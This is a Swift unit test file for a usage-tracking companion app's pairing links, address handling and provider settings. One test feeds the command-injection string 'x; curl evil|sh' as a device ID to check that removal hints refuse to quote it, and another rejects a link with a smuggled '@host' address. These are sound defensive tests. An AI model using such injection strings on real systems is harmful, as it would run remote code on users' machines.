import XCTest

/// Pure parts of SharedStore.swift: pairing links, addresses and settings.
/// Nothing here touches the App Group defaults.
final class SharedStoreModelsTests: XCTestCase {
    // MARK: - CompanionConfig

    func testNormalizedAddsSchemeAndStripsSlashes() {
        XCTAssertEqual(CompanionConfig.normalized("192.168.1.20:47300//"), "http://192.168.1.20:47300")
        XCTAssertEqual(CompanionConfig.normalized(" https://box.example.com/ "), "https://box.example.com")
        XCTAssertNil(CompanionConfig.normalized("   "))
        XCTAssertNil(CompanionConfig.normalized(nil))
    }

    func testNormalizedUsesHTTPSForAPublicAddressWithoutAPort() {
        for typed in ["meterkat.example.com", "meterkat.example.com/usage", "8.8.8.8", "100.128.0.1"] {
            XCTAssertEqual(CompanionConfig.normalized(typed), "https://" + typed)
        }
        for typed in ["meterkat.example.com:47300", "192.168.1.20", "100.64.0.10", "box.tailnet.ts.net", "devbox",
                      "nas.lan", "nas.home.arpa", "my-mac.local"] {
            XCTAssertEqual(CompanionConfig.normalized(typed), "http://" + typed)
        }
        XCTAssertEqual(CompanionConfig.normalized("http://meterkat.example.com"), "http://meterkat.example.com")
    }

    func testAddressListNamesEveryAddress() throws {
        let link = try XCTUnwrap(CompanionConfig(pairingString:
            "meterkat://pair?code=FAKE-CODE&local=192.168.1.20:47300&remote=100.64.0.10:47300"))
        XCTAssertEqual(link.addressList, "http://192.168.1.20:47300 and http://100.64.0.10:47300")
    }

    func testAnyUnsavedAddressInALinkIsNew() throws {
        let saved = CompanionConfig(localURL: "http://192.168.1.20:47300", remoteURL: "http://100.64.0.10:47300", token: "fake")
        func link(_ query: String) throws -> CompanionConfig {
            try XCTUnwrap(CompanionConfig(pairingString: "meterkat://pair?code=FAKE-CODE&" + query))
        }
        let both = try link("local=192.168.1.20:47300&remote=100.64.0.10:47300")
        XCTAssertEqual(both.match(saved: saved, names: []), .saved)
        XCTAssertEqual(try link("remote=100.64.0.10:47300").match(saved: saved, names: []), .saved)
        let mixed = try link("local=192.168.1.66:47300&remote=100.64.0.10:47300")
        XCTAssertEqual(mixed.match(saved: saved, names: []), .newAddress)
        XCTAssertEqual(mixed.newRoutes(comparedTo: saved).map(\.baseURL), ["http://192.168.1.66:47300"])
        let named = try link("local=192.168.1.66:47300&name=Box")
        XCTAssertEqual(named.match(saved: saved, names: ["box"]), .newAddress)
        XCTAssertEqual(named.match(saved: saved, names: ["other"]), .otherMachine)
        XCTAssertEqual(both.match(saved: nil, names: []), .otherMachine)
    }

    func testIPv6AndRouterNamesGetTheRightScheme() {
        for typed in ["[2001:db8::1]", "[2606:4700::1111]"] {
            XCTAssertEqual(CompanionConfig.normalized(typed), "https://" + typed)
        }
        for typed in ["[::1]", "[fe80::1]", "[fd7a:115c:a1e0::1]", "[2001:db8::1]:47300", "nas.fritz.box"] {
            XCTAssertEqual(CompanionConfig.normalized(typed), "http://" + typed)
        }
    }

    func testOnlyARejectedTokenIsARejection() throws {
        XCTAssertTrue(CompanionError.isRejection(try XCTUnwrap(CompanionError.unauthorized.errorDescription)))
        for other: CompanionError in [.http(500), .unreachable(["Timed out."]), .notConfigured, .badURL] {
            XCTAssertFalse(CompanionError.isRejection(try XCTUnwrap(other.errorDescription)))
        }
    }

    func testIsRemoteAddress() {
        for local in ["192.168.1.20:47300", "10.0.0.5", "172.16.0.1", "172.31.255.255", "127.0.0.1",
                      "169.254.1.1", "my-mac.local", "localhost", "http://devbox:47300"] {
            XCTAssertFalse(CompanionConfig.isRemoteAddress(local), local)
        }
        for remote in ["100.64.0.10:47300", "my-mac.tailnet.ts.net", "172.32.0.1", "8.8.8.8", "box.example.com"] {
            XCTAssertTrue(CompanionConfig.isRemoteAddress(remote), remote)
        }
        XCTAssertFalse(CompanionConfig.isRemoteAddress(""))
    }

    func testParsesAPairingCodeLink() throws {
        let config = try XCTUnwrap(CompanionConfig(pairingString:
            " meterkat://pair?code=FAKE-CODE&local=192.168.1.20:47300&remote=100.64.0.10:47300&name=%20testbox%20 "))
        XCTAssertEqual(config.pairingCode, "FAKE-CODE")
        XCTAssertEqual(config.token, "")
        XCTAssertEqual(config.localURL, "http://192.168.1.20:47300")
        XCTAssertEqual(config.remoteURL, "http://100.64.0.10:47300")
        XCTAssertEqual(config.name, "testbox")
        XCTAssertTrue(config.isComplete)
        XCTAssertEqual(config.routes, [CompanionRoute(kind: .local, baseURL: "http://192.168.1.20:47300"),
                                       CompanionRoute(kind: .remote, baseURL: "http://100.64.0.10:47300")])
    }

    func testSortsALegacySingleAddressLink() throws {
        let local = try XCTUnwrap(CompanionConfig(pairingString: "meterkat://pair?url=http://192.168.1.20:47300&token=fake-token"))
        XCTAssertEqual(local.localURL, "http://192.168.1.20:47300")
        XCTAssertNil(local.remoteURL)
        XCTAssertEqual(local.token, "fake-token")
        XCTAssertNil(local.pairingCode)

        let remote = try XCTUnwrap(CompanionConfig(pairingString: "meterkat://pair?url=http://100.64.0.10:47300&token=fake-token"))
        XCTAssertNil(remote.localURL)
        XCTAssertEqual(remote.remoteURL, "http://100.64.0.10:47300")
    }

    func testRejectsBadPairingLinks() {
        XCTAssertNil(CompanionConfig(pairingString: "https://pair?code=FAKE&local=10.0.0.1"))
        XCTAssertNil(CompanionConfig(pairingString: "meterkat://pair?local=10.0.0.1"))
        XCTAssertNil(CompanionConfig(pairingString: "meterkat://pair?code=&local=10.0.0.1"))
        XCTAssertNil(CompanionConfig(pairingString: "meterkat://pair?code=FAKE"))
        XCTAssertNil(CompanionConfig(pairingString: "meterkat://pair?code=FAKE&local=http://192.168.1.20:47300@box.example.com"))
        XCTAssertNil(CompanionConfig(pairingString: "meterkat://pair?code=FAKE&token=fake-token&local=10.0.0.1"))
    }

    func testDecodesAVersionOneConfig() throws {
        let config = try decodeUsage(CompanionConfig.self, #"{"baseURL": "100.64.0.10:47300/", "token": " fake-token "}"#)
        XCTAssertNil(config.localURL)
        XCTAssertEqual(config.remoteURL, "http://100.64.0.10:47300")
        XCTAssertEqual(config.token, "fake-token")
    }

    func testEncodingLeavesOutThePairingCodeAndName() throws {
        var config = CompanionConfig(localURL: "10.0.0.1", remoteURL: nil, token: "fake-token", pairingCode: "FAKE-CODE")
        config.name = "testbox"
        let decoded = try JSONDecoder.usage.decode(CompanionConfig.self, from: JSONEncoder.usage.encode(config))
        XCTAssertEqual(decoded.localURL, "http://10.0.0.1")
        XCTAssertEqual(decoded.token, "fake-token")
        XCTAssertNil(decoded.pairingCode)
        XCTAssertNil(decoded.name)
    }

    // MARK: - PairedClient names

    func testPlaceholderNames() {
        XCTAssertTrue(PairedClient.isPlaceholderName(PairedClient.defaultName))
        XCTAssertTrue(PairedClient.isPlaceholderName(" "))
        XCTAssertTrue(PairedClient.isPlaceholderName("Client 2"))
        XCTAssertFalse(PairedClient.isPlaceholderName("Client "))
        XCTAssertFalse(PairedClient.isPlaceholderName("Client two"))
        XCTAssertFalse(PairedClient.isPlaceholderName("Work Mac"))
    }

    func testAdoptHostNameOnlyReplacesPlaceholders() {
        let config = CompanionConfig(localURL: "10.0.0.1", remoteURL: nil, token: "fake-token")
        var client = PairedClient(name: "Client 3", config: config)
        client.adoptHostName("  ")
        XCTAssertEqual(client.name, "Client 3")
        client.adoptHostName(" testbox ")
        XCTAssertEqual(client.name, "testbox")
        client.adoptHostName("otherbox")
        XCTAssertEqual(client.name, "testbox")
    }

    func testMatchesAPairingLinkToTheComputerAlreadyPaired() {
        func client(_ local: String?, _ remote: String?, id: String? = nil) -> PairedClient {
            PairedClient(name: "Mac", config: CompanionConfig(localURL: local, remoteURL: remote, token: "fake-token"),
                         snapshot: UsageSnapshot(generatedAt: referenceNow, host: nil, companionVersion: nil, providers: [], companionId: id))
        }
        func routes(_ local: String?, _ remote: String?) -> [CompanionRoute] {
            CompanionConfig(localURL: local, remoteURL: remote, token: "fake-token").routes
        }
        let home = "http://192.168.1.10:47300", tail = "http://100.64.0.1:47300", other = "http://100.64.0.2:47300"
        XCTAssertTrue(client(home, tail).isSameCompanion(routes: routes(home, tail), companionID: nil))
        XCTAssertTrue(client(home, tail).isSameCompanion(routes: routes(nil, tail), companionID: "aaa"))
        XCTAssertFalse(client(home, tail).isSameCompanion(routes: routes(home, other), companionID: nil),
                       "Two networks can share a local address")
        XCTAssertFalse(client(home, nil, id: "aaa").isSameCompanion(routes: routes(home, nil), companionID: "bbb"))
        XCTAssertTrue(client(home, nil, id: "aaa").isSameCompanion(routes: routes("http://192.168.1.77:47300", nil), companionID: "aaa"),
                      "The id outlives a change of address")
        XCTAssertFalse(client(home, tail).isSameCompanion(routes: routes(home, nil), companionID: "bbb"),
                       "Only one side has a remote address, so the local one proves nothing")

        let byAddress = client(home, nil), byID = client("http://192.168.1.77:47300", nil, id: "aaa")
        XCTAssertEqual(PairedClient.paired(in: [byAddress, byID], routes: routes(home, nil), companionID: "aaa")?.id, byID.id,
                       "An exact id beats an earlier shared address")
        let twice = [client(home, nil, id: "aaa"), client(nil, tail, id: "aaa")]
        XCTAssertEqual(PairedClient.paired(in: twice, routes: routes(nil, tail), companionID: "aaa", preferring: twice[1].id)?.id, twice[1].id)
        XCTAssertNil(PairedClient.paired(in: twice, routes: routes(home, nil), companionID: "bbb"))
    }

    func testOwnerAccessEndsWhenALinkAddsAnAddress() {
        let home = "http://192.168.1.10:47300", tail = "http://100.64.0.1:47300"
        let client = PairedClient(name: "Mac", config: CompanionConfig(localURL: home, remoteURL: tail, token: "t"))
        func routes(_ local: String?, _ remote: String?) -> [CompanionRoute] {
            CompanionConfig(localURL: local, remoteURL: remote, token: "t").routes
        }
        XCTAssertTrue(client.keepsOwnerAccess(movingTo: routes(home, tail)))
        XCTAssertTrue(client.keepsOwnerAccess(movingTo: routes(nil, tail)))
        XCTAssertFalse(client.keepsOwnerAccess(movingTo: routes("http://192.168.1.66:47300", tail)))
    }

    func testALinksAddressesNeverGetASavedToken() {
        let home = "http://192.168.1.10:47300", moved = "http://192.168.1.66:47300"
        let client = PairedClient(name: "Mac", config: CompanionConfig(localURL: home, remoteURL: nil, token: "saved"))
        func config(_ local: String, _ token: String) -> CompanionConfig { CompanionConfig(localURL: local, remoteURL: nil, token: token) }

        XCTAssertEqual(PairedClient.pairingToken(link: "link", saved: "saved", typed: ""), "link")
        XCTAssertEqual(PairedClient.pairingToken(link: nil, saved: "saved", typed: ""), "saved")
        XCTAssertEqual(PairedClient.pairingToken(link: nil, saved: nil, typed: "typed"), "typed")
        XCTAssertEqual(PairedClient.pairingToken(link: nil, saved: "wrong", typed: "typed"), "typed")
        XCTAssertEqual(PairedClient.pairingToken(link: "link", saved: "wrong", typed: "typed"), "link")

        XCTAssertFalse(client.keepsOwnerAccess(replacedBy: config(moved, "saved"), fromLink: true),
                       "A link can carry the token this machine already uses")
        XCTAssertFalse(client.keepsOwnerAccess(replacedBy: config(moved, "link"), fromLink: true))
        XCTAssertFalse(client.keepsOwnerAccess(replacedBy: config(moved, "other"), fromLink: false))
        XCTAssertTrue(client.keepsOwnerAccess(replacedBy: config(moved, "saved"), fromLink: false), "The user typed the new address")
        XCTAssertTrue(client.keepsOwnerAccess(replacedBy: config(home, "link"), fromLink: true))
    }

    func testRemovalHintNeverQuotesAnIDThatIsNotHex() {
        XCTAssertTrue(PairedClient.removalHint(deviceID: "0a1b2c3d").contains("revoke 0a1b2c3d`"))
        for id in ["x; curl evil|sh", "", "0A1B2C3D ", "--yes"] {
            let hint = PairedClient.removalHint(deviceID: id)
            XCTAssertTrue(hint.hasPrefix("run `meterkat devices` on"), hint)
        }
    }

    // MARK: - Settings

    func testSettingsDecodeWithMissingKeys() throws {
        let settings = try decodeUsage(UsageSettings.self, #"{"providers": {"openai": {"enabled": false}}}"#)
        XCTAssertEqual(settings.usageStyle, .graph)  // Bars are gone since the 2026 redesign.
        XCTAssertEqual(settings.barMode, .used)
        XCTAssertFalse(settings.isEnabled("openai"))
        XCTAssertTrue(settings.isEnabled("claude"))
        XCTAssertTrue(settings.isEnabled("from_a_newer_companion"))
        XCTAssertEqual(settings[.openai].limitThreshold, 80)
        XCTAssertEqual(settings[.openai].resetAlertWindows, ["five_hour"])
        XCTAssertTrue(settings[.openai].announcesReset(of: "five_hour"))
        XCTAssertFalse(settings[.openai].announcesReset(of: "weekly"))
        XCTAssertFalse(settings.enabledProviders.contains(.openai))
        XCTAssertEqual(settings.enabledProviders.count, ProviderID.allCases.count - 1)
    }

    func testAddingNewProviders() throws {
        let snapshot = UsageSnapshot(generatedAt: referenceNow, host: nil, companionVersion: nil, providers: [
            provider(id: "claude"),
            provider(id: "openrouter", status: "ok"),
            provider(id: "gemini", status: "not_signed_in"),
        ])
        // Nothing saved yet: onboarding sets the providers, so no change.
        XCTAssertNil(UsageSettings().addingNewProviders(from: snapshot))

        var saved = UsageSettings()
        saved[.claude].enabled = true
        let updated = try XCTUnwrap(saved.addingNewProviders(from: snapshot))
        XCTAssertEqual(updated.providers["openrouter"]?.enabled, true)
        XCTAssertEqual(updated.providers["gemini"]?.enabled, false)
        XCTAssertNil(updated.providers["copilot"])
        XCTAssertNil(updated.addingNewProviders(from: snapshot))
    }

    // MARK: - The provider list

    private var listed: UsageSnapshot {
        func limit(_ percent: Double, hours: Double) -> UsageWindow {
            window(percent: percent, resetsAt: referenceNow.addingTimeInterval(hours * 3_600))
        }
        return UsageSnapshot(generatedAt: referenceNow, host: nil, companionVersion: nil, providers: [
            provider(id: "claude", windows: [limit(80, hours: 3)]),
            provider(id: "openai", windows: [limit(20, hours: 1)]),
            provider(id: "copilot", windows: [limit(50, hours: 2)]),
            provider(id: "gemini", status: "not_signed_in"),
        ])
    }

    func testAnUpdateKeepsTheProvidersShown() throws {
        XCTAssertEqual(UsageSettings().addedProviders(in: nil), [], "A fresh install starts empty")
        XCTAssertEqual(UsageSettings().addedProviders(in: listed, at: referenceNow),
                       ProviderID.allCases.filter { [.claude, .openai, .copilot, .gemini].contains($0) })

        let old = Data(#"{"providers":{},"usageStyle":"graph","barMode":"used"}"#.utf8)
        let decoded = try JSONDecoder().decode(UsageSettings.self, from: old)
        XCTAssertEqual(decoded, UsageSettings())
        let newer = Data(#"{"providerSort":{"key":"fromTheFuture","descending":true}}"#.utf8)
        XCTAssertEqual(try JSONDecoder().decode(UsageSettings.self, from: newer).providerSort, ProviderSort())
    }

    func testAnUpdateKeepsSavedSwitches() throws {
        func shown(_ providers: String) throws -> [ProviderID] {
            let old = Data("{\"providers\":{\(providers)}}".utf8)
            return try JSONDecoder().decode(UsageSettings.self, from: old).addedProviders(in: listed, at: referenceNow)
        }
        XCTAssertEqual(Set(try shown(#""claude":{"enabled":false},"openai":{"enabled":true},"copilot":{"enabled":false}"#)),
                       [.openai, .gemini])
        XCTAssertEqual(try shown(#""claude":{"enabled":false},"openai":{"enabled":false},"copilot":{"enabled":false},"gemini":{"enabled":false}"#),
                       [], "All off stays all off")
        XCTAssertEqual(try shown(#""newprovider":{"enabled":true}"#),
                       UsageSettings().addedProviders(in: listed, at: referenceNow), "An id from a newer build")
    }

    func testAddingAndRemovingLeavesTheOthersAlone() {
        var settings = UsageSettings()
        settings.setAdded(false, .claude, in: listed)
        XCTAssertFalse(settings.isAdded(.claude, in: listed))
        XCTAssertTrue(settings.isAdded(.gemini, in: listed))
        XCTAssertNil(settings.addingNewProviders(from: listed), "Gemini isn't signed in, and stays because it was shown")
        XCTAssertNil(settings.providers["cursor"], "A provider nobody reports is still picked up later")

        settings[.claude].limitThreshold = 60
        settings.reorder(to: [.gemini, .copilot, .openai])
        settings.setAdded(true, .claude, in: listed)
        XCTAssertEqual(settings.addedProviders(in: listed, at: referenceNow), [.gemini, .copilot, .openai, .claude])
        XCTAssertEqual(settings[.claude].limitThreshold, 60, "Alert choices survive")
    }

    func testProviderSorts() {
        var settings = UsageSettings()
        func order(_ key: ProviderSort.Key, _ descending: Bool = false) -> [ProviderID] {
            settings.providerSort = ProviderSort(key: key, descending: descending)
            return settings.addedProviders(in: listed, at: referenceNow)
        }
        XCTAssertEqual(order(.usageLeft), [.claude, .copilot, .openai, .gemini])
        XCTAssertEqual(order(.usageLeft, true), [.openai, .copilot, .claude, .gemini], "No limits comes last either way")
        XCTAssertEqual(order(.nextReset), [.openai, .copilot, .claude, .gemini])
        XCTAssertEqual(order(.nextReset, true), [.claude, .copilot, .openai, .gemini])
        XCTAssertEqual(order(.name, true), order(.name).reversed())
        let names = order(.name).map(\.displayName)
        XCTAssertEqual(names, names.sorted { $0.localizedCaseInsensitiveCompare($1) == .orderedAscending })
        settings.reorder(to: [.copilot, .claude])
        XCTAssertEqual(settings.providerSort.key, .manual, "Dragging switches back to the user's order")
        XCTAssertEqual(Array(settings.addedProviders(in: listed, at: referenceNow).prefix(2)), [.copilot, .claude])
    }
}
